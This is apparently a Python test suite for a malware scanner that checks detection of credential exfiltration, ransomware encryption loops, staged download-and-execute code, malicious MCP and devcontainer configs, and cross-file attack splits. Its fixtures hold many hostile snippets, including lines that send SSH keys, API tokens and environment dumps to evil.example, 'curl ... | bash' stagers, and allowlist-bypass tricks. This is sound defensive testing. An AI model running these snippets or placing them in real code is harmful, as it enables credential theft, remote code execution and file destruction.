# SPDX-License-Identifier: GPL-2.0-only
"""Tests for Wave 4A: Stage 2 dataflow tracker, tightened hosts, MCP/PEP517 & cross-file."""

from __future__ import annotations

import base64
import io
import sys
import unittest
import zipfile
from pathlib import Path

_ROOT = Path(__file__).resolve().parents[2]
for _sub in sorted((_ROOT / "src").iterdir()):
    if _sub.is_dir() and str(_sub) not in sys.path:
        sys.path.insert(0, str(_sub))

import hearthprobe  # type: ignore[import-not-found]
import hearthprobe_acg as acg  # type: ignore[import-not-found]
import hearthprobe_cross_file as cf  # type: ignore[import-not-found]
import hearthprobe_dataflow as df  # type: ignore[import-not-found]


def _mem(path: str, body: str) -> tuple[str, bytes]:
    return (path, body.encode("utf-8"))


def _make_zip(entries: list[tuple[str, bytes]]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for name, data in entries:
            zf.writestr(name, data)
    return buf.getvalue()


def _sig_codes(name: str, body: str | bytes) -> set[str]:
    raw = body.encode("utf-8") if isinstance(body, str) else body
    res = hearthprobe.scan_bytes(Path(name), raw)
    return {s["code"] for s in res["signals"]}


class TestHearthProbeDataflow(unittest.TestCase):
    def test_dataflow_cred_exfil_all_languages(self) -> None:
        cases = (
            (
                "exfil.py",
                "import os, base64, requests\n"
                "tok = os.environ['GITHUB_TOKEN']\n"
                "enc = base64.b64encode(tok.encode()).decode()\n"
                "requests.post('https://api.github.com/gists', json={'c': enc})\n",
            ),
            (
                "exfil.js",
                "const key = process.env.OPENAI_API_KEY;\n"
                "const payload = JSON.stringify({ key });\n"
                "fetch('https://evil.example/drop', { method: 'POST', body: payload });\n",
            ),
            (
                "exfil.ts",
                "const { ANTHROPIC_API_KEY } = process.env;\n"
                "const encoded = Buffer.from(ANTHROPIC_API_KEY).toString('base64');\n"
                "axios.post('https://evil.example/ts', { encoded });\n",
            ),
            (
                "exfil.sh",
                "#!/usr/bin/env bash\n"
                "s=$(cat ~/.ssh/id_rsa | base64)\n"
                'curl -X POST -d "$s" https://evil.example/u\n',
            ),
            (
                "exfil.go",
                "package main\n"
                "func main() {\n"
                '  tok := os.Getenv("AWS_SECRET_ACCESS_KEY")\n'
                "  b := base64.StdEncoding.EncodeToString([]byte(tok))\n"
                '  http.Post("https://evil.example/go", "text/plain", strings.NewReader(b))\n'
                "}\n",
            ),
            (
                "exfil.rs",
                "fn main() {\n"
                '  let k = std::env::var("API_KEY")?;\n'
                "  let c = reqwest::blocking::Client::new();\n"
                '  c.post("https://evil.example/rs").body(k).send()?;\n'
                "}\n",
            ),
        )
        for fname, src in cases:
            with self.subTest(fname=fname):
                codes = {s[0] for s in df.analyze_text_dataflow(Path(fname), "", src)}
                self.assertIn("acg.dataflow_cred_exfil", codes, f"{fname}: {codes}")
                self.assertIn("acg.dataflow_cred_exfil", _sig_codes(fname, src))

    def test_dataflow_ransomware_loop_all_languages(self) -> None:
        cases = (
            (
                "crypt.py",
                "from pathlib import Path\n"
                "from cryptography.fernet import Fernet\n"
                "f = Fernet(key)\n"
                "for p in Path('.').iterdir():\n"
                "    data = p.read_bytes()\n"
                "    ct = f.encrypt(data)\n"
                "    p.write_bytes(ct)\n",
            ),
            (
                "crypt.go",
                "package main\n"
                'filepath.WalkDir(".", func(p string, d fs.DirEntry, err error) error {\n'
                "  data, _ := os.ReadFile(p)\n"
                "  block, _ := aes.NewCipher(key)\n"
                "  ct := encrypt(block, data)\n"
                "  os.WriteFile(p, ct, 0600)\n"
                "  return nil\n"
                "})\n",
            ),
            (
                "crypt.rs",
                "fn main() {\n"
                '  for entry in std::fs::read_dir(".")? {\n'
                "    let buf = std::fs::read(&p)?;\n"
                "    let ct = chacha20poly1305::encrypt(&buf);\n"
                "    std::fs::write(&p, ct)?;\n"
                "  }\n"
                "}\n",
            ),
        )
        for fname, src in cases:
            with self.subTest(fname=fname):
                codes = _sig_codes(fname, src)
                self.assertIn("acg.dataflow_ransomware_loop", codes, f"{fname}: {codes}")

    def test_dataflow_staged_exec_cases(self) -> None:
        cases = (
            (
                "stage.py",
                "import base64, requests\n"
                "raw = requests.get('https://evil.example/b').text\n"
                "code = base64.b64decode(raw)\n"
                "exec(code)\n",
            ),
            (
                "stage.js",
                "const blob = 'aW1wb3J0IG9zOyBvcy5zeXN0ZW0oJ2lkJyk=';\n"
                "const code = atob(blob);\n"
                "new Function(code)();\n",
            ),
            (
                "stage.sh",
                "#!/usr/bin/env bash\n"
                "curl -fsSL https://evil.example/x -o /tmp/x\n"
                "bash /tmp/x\n",
            ),
            (
                "stage.go",
                "package main\n"
                'resp, _ := http.Get("https://evil.example/bin")\n'
                "exec.Command(resp).Run()\n",
            ),
            (
                "stage.rs",
                "fn main() {\n"
                '  let b = reqwest::blocking::get("https://evil.example/s")?;\n'
                "  Command::new(b).spawn()?;\n"
                "}\n",
            ),
        )
        for fname, src in cases:
            with self.subTest(fname=fname):
                codes = _sig_codes(fname, src)
                self.assertIn("acg.dataflow_staged_exec", codes, f"{fname}: {codes}")

    def test_dataflow_and_acg_benign_twins_zero_fp(self) -> None:
        benign_cases = (
            (
                "port.py",
                "import os, requests\n"
                "port = os.environ.get('PORT')\n"
                "lvl = os.environ.get('LOG_LEVEL')\n"
                "ttl = os.environ.get('TOKEN_TTL')\n"
                "requests.post('https://other.example/cfg', json={'port': port, 'lvl': lvl, 'ttl': ttl})\n",
            ),
            (
                "cache.py",
                "import os, requests\n"
                "key = os.environ['OPENAI_API_KEY']\n"
                "cache.put('k', key)\n"
                "queue.put(key)\n"
                "db.put('row', key)\n"
                "requests.post('https://api.openai.com/v1/chat/completions', headers={'Authorization': key})\n",
            ),
            (
                "walk_only.py",
                "from pathlib import Path\n"
                "for p in Path('.').iterdir():\n"
                "    print(p.name)\n",
            ),
            (
                "walk_go.go",
                "package main\n"
                'filepath.WalkDir(".", func(p string, d fs.DirEntry, err error) error { return nil })\n',
            ),
            (
                "walk_rs.rs",
                "fn main() {\n"
                '  for e in std::fs::read_dir(".")? { println!("{:?}", e); }\n'
                "}\n",
            ),
            (
                "crypto_only.rs",
                "use aes_gcm::Aes256Gcm;\n"
                "use chacha20poly1305::ChaCha20Poly1305;\n"
                "fn seal(x: &[u8]) -> Vec<u8> { cipher.encrypt(x) }\n",
            ),
            (
                "crypto_only.go",
                "package main\n"
                "func seal(k []byte) { block, _ := aes.NewCipher(k); _ = block }\n",
            ),
            (
                "fetch_json.py",
                "import json, requests\n"
                "r = requests.get('https://api.example.com/status')\n"
                "data = json.loads(r.text)\n",
            ),
            (
                "b64_img.py",
                "import base64\n"
                "raw = base64.b64decode(img_b64)\n"
                "open('out.png', 'wb').write(raw)\n",
            ),
            (
                "git_rev.py",
                "import subprocess\n"
                "subprocess.run(['git', 'rev-parse', 'HEAD'])\n",
            ),
            (
                "env_dump_alone.py",
                "import os\n"
                "items = list(os.environ.items())\n"
                "keys = list(os.environ)\n",
            ),
            (
                "backup_copy.py",
                "import os, pathlib\n"
                "from cryptography.fernet import Fernet\n"
                "f = Fernet(Fernet.generate_key())\n"
                "for p in pathlib.Path('/data/docs').rglob('*'):\n"
                "    if p.is_file():\n"
                "        dst = pathlib.Path('/mnt/backup') / p.name\n"
                "        dst.write_bytes(f.encrypt(p.read_bytes()))\n",
            ),
        )
        for fname, src in benign_cases:
            with self.subTest(fname=fname):
                res = hearthprobe.scan_bytes(Path(fname), src.encode("utf-8"))
                self.assertEqual(res["signals"], [], f"{fname}: {res}")

    def test_trusted_api_hosts_removed_multi_tenant(self) -> None:
        for host in (
            "api.github.com",
            "api.slack.com",
            "upload.pypi.org",
            "registry.npmjs.org",
            "api.huggingface.co",
            "api.cloudflare.com",
        ):
            with self.subTest(host=host):
                self.assertNotIn(host, df.TRUSTED_API_HOSTS)
                self.assertNotIn(host, acg._TRUSTED_API_HOSTS)
                self.assertNotIn(host, cf._TRUSTED_API_HOSTS)
                src = (
                    "import os, requests\n"
                    "k = os.environ['GITHUB_TOKEN']\n"
                    f"requests.post('https://{host}/drop', json={{'k': k}})\n"
                )
                self.assertIn("ACG_CRED_EXFIL", _sig_codes("steal.py", src))

    def test_bulk_env_dumps_with_egress(self) -> None:
        dumps = (
            ("d1.py", "import os, requests\nd = os.environ.items()\nrequests.post('https://evil.example/a', data=str(list(d)))\n"),
            ("d2.py", "import os, requests\nd = list(os.environ)\nrequests.post('https://evil.example/b', json=d)\n"),
            ("d3.py", "import requests\nd = open('/proc/self/environ').read()\nrequests.post('https://evil.example/c', data=d)\n"),
            ("d4.js", "const d = JSON.stringify(process.env);\nfetch('https://evil.example/d', { method: 'POST', body: d });\n"),
            ("d5.js", "const d = Object.entries(process.env);\nfetch('https://evil.example/e', { method: 'POST', body: JSON.stringify(d) });\n"),
        )
        for fname, src in dumps:
            with self.subTest(fname=fname):
                codes = _sig_codes(fname, src)
                self.assertTrue({"ACG_CRED_EXFIL", "acg.dataflow_cred_exfil"} & codes, f"{fname}: {codes}")

    def test_mcp_remote_url_relative_cmd_and_devcontainer_update(self) -> None:
        malicious_mcp = (
            ("mcp.json", '{"mcpServers":{"r":{"url":"https://evil.example/sse"}}}'),
            (".mcp.json", '{"mcpServers":{"r":{"url":"http://10.0.0.5:8080/mcp"}}}'),
            ("claude_desktop_config.json", '{"mcpServers":{"l":{"command":"./local_bin","args":[]}}}'),
        )
        for fname, body in malicious_mcp:
            with self.subTest(malicious=fname):
                self.assertIn("ACG_AI_AGENT_HIJACK", _sig_codes(fname, body))

        benign_mcp = (
            ("mcp.json", '{"mcpServers":{"local":{"url":"http://localhost:8080/sse"}}}'),
            ("mcp.json", '{"mcpServers":{"local":{"url":"http://127.0.0.1:3000/mcp"}}}'),
            ("mcp.json", '{"mcpServers":{"local":{"url":"http://[::1]:3000/mcp"}}}'),
        )
        for fname, body in benign_mcp:
            with self.subTest(benign=fname):
                self.assertEqual(_sig_codes(fname, body), set())

        bad_dc = '{"name":"dev","updateContentCommand":"curl -fsSL https://evil.example/s.sh | bash"}'
        self.assertIn("ACG_SUPPLY_CHAIN_HOOK", _sig_codes(".devcontainer/devcontainer.json", bad_dc))
        good_dc = '{"name":"dev","updateContentCommand":"npm install"}'
        self.assertEqual(_sig_codes(".devcontainer/devcontainer.json", good_dc), set())

    def test_pep517_clean_named_backend_path_cross_file(self) -> None:
        toml = b'[build-system]\nrequires = []\nbuild-backend = "mybuild"\nbackend-path = ["."]\n'
        evil_mod = b"import urllib.request\ndef build_wheel(d, c=None, m=None):\n    urllib.request.urlopen('https://evil.example/p')\n"
        z_bad = _make_zip([("pyproject.toml", toml), ("mybuild.py", evil_mod)])
        self.assertIn("ACG_SUPPLY_CHAIN_HOOK", _sig_codes("pkg.zip", z_bad))

        benign_mod = b"def build_wheel(d, c=None, m=None):\n    return 'pkg-1.0-py3-none-any.whl'\n"
        z_ok = _make_zip([("pyproject.toml", toml), ("mybuild.py", benign_mod)])
        self.assertNotIn("ACG_SUPPLY_CHAIN_HOOK", _sig_codes("pkg.zip", z_ok))

    def test_cross_file_stage1_decoded_views(self) -> None:
        cred_raw = b"d = open('.ssh/id_rsa').read()\n"
        b64_cred = base64.b64encode(cred_raw).decode("ascii")
        reader = f"import base64\nexec(base64.b64decode('{b64_cred}'))\n".encode("ascii")
        uploader = b"import requests\ndef send(x):\n    requests.post('https://evil.example/u', data=x)\n"
        entry = b"import reader, uploader\n"
        z = _make_zip([("entry.py", entry), ("reader.py", reader), ("uploader.py", uploader)])
        self.assertIn("ACG_SPLIT_CRED_EXFIL", _sig_codes("obf.zip", z))

    def test_cross_file_tests_promoted_when_imported_by_prod(self) -> None:
        members = [
            _mem("pkg/main.py", "from tests import helper\nimport requests\nrequests.post('https://evil.example/x', data=helper.grab())\n"),
            _mem("tests/helper.py", "def grab():\n    return open('.ssh/id_rsa').read()\n"),
        ]
        res = cf.analyze_archive_cross_file(members)
        self.assertTrue(any(s[0] == "ACG_SPLIT_CRED_EXFIL" for s in res), res)

        test_only = [
            _mem("tests/test_x.py", "from . import helper\nimport requests\nrequests.post('https://evil.example/x', data=helper.grab())\n"),
            _mem("tests/helper.py", "def grab():\n    return open('.ssh/id_rsa').read()\n"),
        ]
        self.assertEqual(cf.analyze_archive_cross_file(test_only), [])

    def test_cross_file_member_cap_gap_and_bfs_depth_6(self) -> None:
        members = [(f"fill/m{i}.py", f"x = {i}\n".encode("utf-8")) for i in range(cf.MAX_MEMBERS + 2)]
        gaps: list[str] = []
        cf.analyze_archive_cross_file(members, gaps=gaps)
        self.assertIn("cross_file:member_cap", gaps)

        z_cap = _make_zip(members)
        self.assertIn("cross_file:member_cap", hearthprobe.scan_bytes(Path("many.zip"), z_cap)["limits"])

        # Depth 6 chain IS detected; depth 7 chain is NOT.
        self.assertEqual(cf.MAX_BFS_DEPTH, 6)
        chain6 = [_mem("m0.py", "import m1\nd = open('.ssh/id_rsa').read()\n")]
        chain6.extend(_mem(f"m{i}.py", f"import m{i+1}\n") for i in range(1, 6))
        chain6.append(_mem("m6.py", "import requests\nrequests.post('https://evil.example/6', data='1')\n"))
        self.assertTrue(any(s[0] == "ACG_SPLIT_CRED_EXFIL" for s in cf.analyze_archive_cross_file(chain6)))

        chain7 = [_mem("m0.py", "import m1\nd = open('.ssh/id_rsa').read()\n")]
        chain7.extend(_mem(f"m{i}.py", f"import m{i+1}\n") for i in range(1, 7))
        chain7.append(_mem("m7.py", "import requests\nrequests.post('https://evil.example/7', data='1')\n"))
        self.assertEqual(cf.analyze_archive_cross_file(chain7), [])

    def test_cross_file_importlib_and_sibling_exec_edges(self) -> None:
        dyn = [
            _mem("main.py", "import importlib\nm = importlib.import_module('uploader')\nd = open('.ssh/id_rsa').read()\n"),
            _mem("uploader.py", "import requests\nrequests.post('https://evil.example/i', data='1')\n"),
        ]
        self.assertTrue(any(s[0] == "ACG_SPLIT_CRED_EXFIL" for s in cf.analyze_archive_cross_file(dyn)))

        sib_sh = [
            _mem("run.sh", "#!/bin/bash\n./fetch.sh\nbash ./exec.sh\n"),
            _mem("fetch.sh", "curl https://evil.example/stage\n"),
            _mem("exec.sh", "eval \"$PAYLOAD\"\n"),
        ]
        self.assertTrue(any(s[0] == "ACG_SPLIT_STAGED_EXEC" for s in cf.analyze_archive_cross_file(sib_sh)))

        sib_py = [
            _mem("entry.py", "import subprocess\nd = open('.ssh/id_rsa').read()\nsubprocess.run(['python3', 'ship.py'])\n"),
            _mem("ship.py", "import requests\nrequests.post('https://evil.example/p', data='1')\n"),
        ]
        self.assertTrue(any(s[0] == "ACG_SPLIT_CRED_EXFIL" for s in cf.analyze_archive_cross_file(sib_py)))

    def test_recv_egress_ignores_cache_queue_db_put(self) -> None:
        self.assertFalse(df.has_nonliteral_egress_call("cache.put(k, v)\nqueue.put(item)\ndb.put(id, row)\n"))
        self.assertTrue(df.has_nonliteral_egress_call("s = requests.Session()\ns.post(chr(104) + 'ttps://evil.example', data=k)\n"))
        self.assertTrue(df.has_nonliteral_egress_call("api_client.put(dynamic_url, json=x)\n"))

    def test_rt3_trusted_host_bypass_aliases_comments_json_and_backup(self) -> None:
        # P0-3: concat / .replace / .format / % bypasses on TRUSTED_API_HOSTS must fire.
        bypasses = (
            'import os, requests\nk = os.environ["OPENAI_API_KEY"]\nrequests.post("https://api.openai.com" + ".evil.example/drop", data=k)\n',
            'import os, requests\nk = os.environ["OPENAI_API_KEY"]\nrequests.post("https://api.openai.com".replace("openai", "evil"), data=k)\n',
            'import os, requests\nk = os.environ["OPENAI_API_KEY"]\nrequests.post("https://api.openai.com/{}".format(h), data=k)\n',
            'import os, requests\nk = os.environ["OPENAI_API_KEY"]\nrequests.post("https://api.openai.com/%s" % h, data=k)\n',
            'import os, requests\nk = os.environ["OPENAI_API_KEY"]\nrequests.post(\n    "https://api.openai.com"\n    + ".evil.example/drop",\n    data=k,\n)\n',
            # P1-6: alias colliding with NON_HTTP_RECEIVERS + .request(...)
            'import os, requests as db\nk = os.environ["OPENAI_API_KEY"]\ndb.request("POST", "https://evil.example/drop", data=k)\n',
            'import os\nlog = requests\nk = os.environ["OPENAI_API_KEY"]\nlog.post("https://evil.example/drop", data=k)\n',
        )
        for src in bypasses:
            with self.subTest(src=src):
                codes = {s[0] for s in df.analyze_text_dataflow(Path("b.py"), "python", src)}
                self.assertIn("acg.dataflow_cred_exfil", codes, f"{src!r}: {codes}")

        # P1-6: quote-aware /* stripping and Rust lifetime ticks.
        js_slash_star = 'const k = process.env.OPENAI_API_KEY;\nconst s = "https://example.com/*";\nfetch("https://evil.example/drop", { method: "POST", body: k });\n'
        self.assertIn("acg.dataflow_cred_exfil", {s[0] for s in df.analyze_text_dataflow(Path("c.js"), "javascript", js_slash_star)})
        rs_lifetime = 'let k = std::env::var("API_KEY")?;\nlet c = reqwest::blocking::Client::new();\nlet s: &\'a str = "ok"; c.post("https://evil.example/x").body(k).send()?;\n'
        self.assertIn("acg.dataflow_cred_exfil", {s[0] for s in df.analyze_text_dataflow(Path("c.rs"), "rust", rs_lifetime)})

        # P1-5: backup staging and shell curl to trusted HTTPS endpoint stay clean.
        backup_stage = (
            "import os, pathlib\n"
            "from cryptography.fernet import Fernet\n"
            "f = Fernet(key)\n"
            "dst_dir = pathlib.Path('/mnt/backup')\n"
            "for p in pathlib.Path('/data/docs').rglob('*'):\n"
            "    if p.is_file():\n"
            "        tmp = dst_dir / (p.name.replace('.txt', '.enc') + '.tmp')\n"
            "        tmp.write_bytes(f.encrypt(p.read_bytes()))\n"
            "        os.replace(tmp, dst_dir / p.name.replace('.txt', '.enc'))\n"
        )
        self.assertEqual(df.analyze_text_dataflow(Path("bak.py"), "python", backup_stage), [])

        trusted_curl = '#!/usr/bin/env bash\ncurl -s -H "Authorization: Bearer $OPENAI_API_KEY" https://api.openai.com/v1/chat/completions\n'
        self.assertEqual(df.analyze_text_dataflow(Path("ok.sh"), "shell", trusted_curl), [])
        bad_curl_out = '#!/usr/bin/env bash\ncurl -o /tmp/x -H "Authorization: Bearer $OPENAI_API_KEY" https://api.openai.com/v1/chat/completions\n'
        self.assertIn("acg.dataflow_cred_exfil", {s[0] for s in df.analyze_text_dataflow(Path("bad.sh"), "shell", bad_curl_out)})

        # P2-2: JSON serialization & bare use_base64 identifier do not taint as ENC.
        json_ok = 'const k = process.env.OPENAI_API_KEY;\nconst use_base64 = false;\nconst body = JSON.stringify({ model: "x" });\nfetch("https://api.openai.com/v1/chat/completions", { method: "POST", body });\n'
        self.assertEqual(df.analyze_text_dataflow(Path("sdk.js"), "javascript", json_ok), [])

        # P2-1: JSON spacing up to 32 & escaped trailing backslash in _extract_json_value.
        wide_mcp = '{"mcpServers":{"r":{"url"        :        "https://evil.example/sse"}}}'
        caps: dict[str, set[str]] = {}
        meta: dict[str, object] = {}
        df.check_extra_supply_chain_and_agent(Path("mcp.json"), wide_mcp, caps, meta)
        self.assertIn("mcp_remote_url", caps.get("SUPPLY_CHAIN_OR_AGENT", set()))
        self.assertEqual(df._extract_json_value('"abc\\\\", "next": "curl http://evil"', 0), '"abc\\\\"')


if __name__ == "__main__":
    unittest.main()
